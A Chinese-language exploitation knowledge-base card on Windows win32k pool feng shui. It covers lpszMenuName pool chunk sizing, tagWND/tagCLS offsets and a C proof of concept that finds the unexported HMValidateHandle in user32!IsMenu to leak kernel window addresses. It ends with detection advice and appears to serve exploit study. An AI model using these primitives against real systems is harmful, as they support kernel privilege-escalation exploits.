---
id: binary-pwn-kernel-lpszmenuname-registerclass-pool-size-formula-tagwnd-tagcls-offset
title: 窗口类菜单名 lpszMenuName 的 Paged Session Pool 块大小公式：长度≥0x10 时 2n+0x20、否则 0x20（Ustx 块，UNICODE）；tagWND+0x98→tagCLS+0x88 取指针，HMValidateHandle 泄露 tagWND，UnregisterClass 释放
type: scenario
domain: binary
path: binary/pwn/kernel
technique: lpszmenuname-registerclass-pool-size-formula-tagwnd-tagcls-leak
tags:
- pwn
- kernel
- windows
- win32k
- pool-feng-shui
- pool-spray
- lpszmenuname
- size-formula
- hmvalidatehandle
- tagwnd
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1402
  verified_at: '2026-12-20T02:57:16+08:00'
  notes: 已对照原文与图30-39核对：tagWND+0x98→tagCLS、tagCLS+0x88→lpszMenuName、_THRDESKHEAD.pSelf@0x20、IsMenu 中扫 0x30 字节 0x02B2/0xE8 定位 HMValidateHandle 的代码、!pool 中 Ustx 块（nSize=0x20→size 60 的 db 41 00 41 00…）与实测表/公式 n>=0x10?2n+0x20:0x20、UnregisterClass 释放均与原文一致。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-lpszmenuname-registerclass-pool-size-formula-tagwnd-tagcls-offset/
draft: false
kb_aliases:
- lpszMenuName pool size
- Ustx USERTAG_TEXT
- RegisterClassExA 菜单名 池
- tagWND 0x98 tagCLS 0x88
- UnregisterClass 释放池
- HMValidateHandle tagWND pSelf
- IsMenu 0x02B2 0xE8 找 HMValidateHandle
- 0x20 0x60 0x80 0xa0 池块
---

## 一句话结论

窗口类菜单名（`WNDCLASSEXA.lpszMenuName`）是一个可控的 **小尺寸 Paged Session Pool 分配器**：`RegisterClassExA` 登记长度为 `n` 字节的菜单名（系统按 UNICODE 存储），`!pool` 实测生成的 `Ustx` 块大小为 **`n >= 0x10 ? n * 2 + 0x20 : 0x20`**（0x01→0x20 … 0x10→0x40、0x20→0x60、0x30→0x80、0x40→0xa0），正好补上 CreateBitmap 够不着的 0x20–0xa0 段；`UnregisterClass` 释放。测量方法：`HMValidateHandle`（未导出，从 `user32!IsMenu` 机器码中按 `0x02B2`/`0xE8` 定位）返回的桌面堆映射中取 `tagWND` 的 `_THRDESKHEAD.pSelf` 得内核地址，`tagWND+0x98 → tagCLS`、`tagCLS+0x88 → lpszMenuName`（Win7 x64 符号偏移），再 `!pool` 该指针。

## 原理

- **分配点**：`RegisterClassExA(&wns)` 时内核把 `wns.lpszMenuName` 指向的字符串拷贝进池；原文在 `CreateWindowExA` 之类路径上观察该块 tag 为 `Ustx`（`Pooltag Ustx : USERTAG_TEXT, Binary : win32k!NtUserDrawCaptionTemp`），位于 Paged session pool。
- **UNICODE 双字节**：原文用 A 系列函数（`RegisterClassExA`）但系统内部扩充为 W 系列（"A 系列函数会扩充为 W 系列函数"），菜单名按 UNICODE 存 → `n` 个 CHAR 占 2n 字节，加结尾与块头/开销后得到公式 `if (nMalloc >= 0x10) nSize = nMalloc * 2 + 0x20; else nSize = 0x20`（原文注明忽略内存对齐，需实测）。
- **实测表**（`!pool` 的 size，含池头）：
  ```
  0x01 => 0x20
  0x03 => 0x20
  0x05 => 0x20
  0x06 => 0x20
  0x10 => 0x40
  0x20 => 0x60
  0x30 => 0x80
  0x40 => 0xa0
  ```
  例：`nSize = 0x20`、`memset(menuName, 0x41, nSize)` 的 `CHAR` 缓冲区 → `!pool` 显示 `size: 60 (Allocated) *Ustx`，`db` 内容 `41 00 41 00 41 00 …`（UNICODE 的 "A.A.A…"）。
- **如何找到 lpszMenuName 指针（验证/测量）**：
  - `tagWND` 的 `head` 是 `_THRDESKHEAD`（`win32k!tagWND -b head` 显示 `+0x000 head : _THRDESKHEAD`），`_THRDESKHEAD.pSelf` 在 `+0x020`，是对象内核地址。
  - `tagWND + 0x98 → pcls (tagCLS)`；`tagCLS + 0x88 → lpszMenuName : Ptr64 Uint2B`（`kd> dt win32k!tagCLS` 的 Win7 x64 符号；作者在 Win7 x64 截图取偏移，并提示“Win7 的数据在后续系统大多成立”，属调试小技巧）。
  - WinDbg 验证：`dq poi(rbx+98)+88 l1` 得 lpszMenuName 指针；`!pool <ptr>` 看 `Ustx` 块 size；`db <ptr>` 看 UNICODE 内容。
- **HMValidateHandle 泄露 tagWND**：内核桌面堆映射到用户态（只读）；`HMValidateHandle(hwnd, 1)` 返回 `tagWND` 在该映射中的地址（`tagWND->pSelf` 即内核地址）。该函数未导出，但在导出的 `user32!IsMenu` 中被调用：在 IsMenu 前 0x30 字节内扫 `0x02B2`(WORD) 后接 `0xE8`(BYTE, call rel32)，按 `Address = *(DWORD*)(pfnIsMenu + i + 1) + pfnIsMenu + i + 5` 算出 `pfnHMValidateHandle`。原文测试该函数支持到 Windows RS3。
- **释放**：`UnregisterClass(&wns, NULL)`。

## 触发条件

- 可调用 `RegisterClassExA/W` + `CreateWindowExA`（原文测试环境 Win8.1 x64，符号取自 Win7 x64）；
- 需要一个 **0x20–0xa0** 的 Paged Session Pool 可控分配对象（池风水小尺寸段），且调用方不介意创建窗口类/窗口；
- 验证/测量需要：未修补的 `HMValidateHandle` 路线（作者测试到 RS3）或已知 `tagWND`/`tagCLS` 偏移；`tagWND+0x98`、`tagCLS+0x88` 偏移按系统版本核对。

## 利用步骤

1. 构造 `WNDCLASSEXA wns = {}`：`lpszClassName="AAAA"`、`lpfnWndProc=DefWindowProcA`、`lpszMenuName = new CHAR[nSize]`（`memset(0x41)`）、`cbSize = sizeof(wns)`。
2. `RegisterClassExA(&wns)` → 内核分配 `Ustx` 菜单名块（大小按公式）。
3. `CreateWindowExA(...)` 建窗口；用扫 `IsMenu` 得到的 `pHMValidateHandle(hwnd, 1)` 取 `tagWND`，`tagWND->pSelf` 得内核地址。
4. WinDbg：`dq poi(wndAddr+0x98)+0x88 l1` 取 `lpszMenuName` 指针 → `!pool <ptr>` 读 size → `db <ptr>` 看 UNICODE 数据。
5. 换不同 `nSize`（0x01/0x03/0x05/0x06/0x10/0x20/0x30/0x40）重复，拟合出 `n>=0x10 ? 2n+0x20 : 0x20`；在池风水布局中用该尺寸做 0x200/0xC0 等填充。
6. 释放：`UnregisterClass(&wns, NULL)`（销毁窗口/类后内核释放该块）。

## PoC

```c
// 1) 定位未导出 HMValidateHandle：在 user32!IsMenu 中找 0x02B2(WORD) 后紧跟 0xE8(call rel32)
HMODULE hModule = LoadLibraryA("USER32.DLL");
PBYTE pfnIsMenu = (PBYTE)GetProcAddress(hModule, "IsMenu");
for (INT i = 0; i < 0x30; i++) {
    if (*(WORD *)(i + pfnIsMenu) != 0x02B2) continue;
    i += 2;
    if (*(BYTE *)(i + pfnIsMenu) != 0xE8) continue;
    DWORD64 Address = (DWORD64)(*(DWORD *)(i + pfnIsMenu + 1)) + (DWORD64)pfnIsMenu;
    Address += i + 5;
    pfnHMValidateHandle = (PVOID(__fastcall *)(HANDLE, BYTE))Address;
    break;
}

// 2) 用窗口类菜单名分配可控尺寸的池块并测量
VOID leakLpszMenuName()
{
    WNDCLASSEXA wns = {};
    int nSize = 0x20;                         // 换 0x01/0x03/0x05/0x06/0x10/0x30/0x40 测表
    CHAR* menuName = new CHAR[nSize];
    memset(menuName, 0x41, nSize);
    wns.lpszClassName = "AAAA";
    wns.lpfnWndProc = DefWindowProcA;
    wns.lpszMenuName = menuName;
    wns.cbSize = sizeof(wns);
    if (!RegisterClassExA(&wns)) { std::cout << "[+] RegisterClass failed!!!" << std::endl; return; }
    HWND hwnd = CreateWindowExA(0, wns.lpszClassName, NULL, NULL, CW_USEDEFAULT, CW_USEDEFAULT,
                                CW_USEDEFAULT, CW_USEDEFAULT, NULL, NULL, NULL, NULL);
    PTHRDESKHEAD tagWND = (PTHRDESKHEAD)pHMValidateHandle(hwnd, 1);
    DWORD64 wndAddr = (DWORD64)tagWND->pSelf;   // tagWND 内核地址
    __debugbreak();
    std::cout << "[+] tagWND addr is: " << std::hex << wndAddr << std::endl;
}
// WinDbg: dq poi(wndAddr+0x98)+0x88 l1 -> lpszMenuName 指针; !pool <ptr> -> *Ustx size ...
//         释放: UnregisterClass(&wns, NULL);
// 实测公式: size = (n >= 0x10) ? n * 2 + 0x20 : 0x20
```

## 变体与关联

- **变体**：用 `RegisterClassExW` 直接传 UTF-16 字符串时 `n` 的计数口径不同，需重测；`lpszMenuName` 也可作为“地址泄露”对象（1703–1709 版本的 GdiSharedHandleTable 替代路线之一，见关联卡）；不同 Windows 版本的 `tagWND/tagCLS` 偏移会变（本例为 Win7 x64 符号：tagWND+0x98、tagCLS+0x88，另有资料在更新版本用 tagWND+0xa8、tagCLS+0x98）。
- **关联**：[[binary-pwn-kernel-createbitmap-paged-session-pool-size-width-formula-deleteobject]]（≥0x370 的 CreateBitmap 分配器）、[[binary-pwn-kernel-win32k-pool-fengshui-seven-step-0x200-hole-layout-rules]]（七步池风水布局）、[[binary-pwn-kernel-gdi-bitmap-palette-pvscan0-arbitrary-rw]]（GDI 任意读写及 pre-1607/1607–1703/1703–1709/1709+ 的地址泄露路线）、[[binary-pwn-kernel-cve-2015-2546-win32k-tagpopupmenu-uaf-accelerator-spray]]、[[binary-pwn-kernel-cve-2019-0808-win32k-mnmenu-null-page-or-write-tagwnd-lpe]]（HMValidateHandle 定位的其它用法）。

## 检测与防御

- 监控进程大量 `RegisterClassEx`/`CreateWindowEx` 与异常长度的类菜单名字符串（UNICODE 内容重复同一字节、如 `41 00 41 00 …`）；限制 USER/GDI 句柄配额。
- 版本缓解：微软后续已对 `HMValidateHandle` 滥用/地址泄露做限制（作者测试只到 RS3），更新系统并按公告收紧；本题类偏移随版本变化，防御侧开启内核缓解（HVCI、SMEP/SMAP）。
- 根因仍在漏洞本身（vul buffer 可落入填充对象旁边的布局前提由可大量池分配引起）；对 win32k 攻击面可做池喷射行为检测与事件审计。
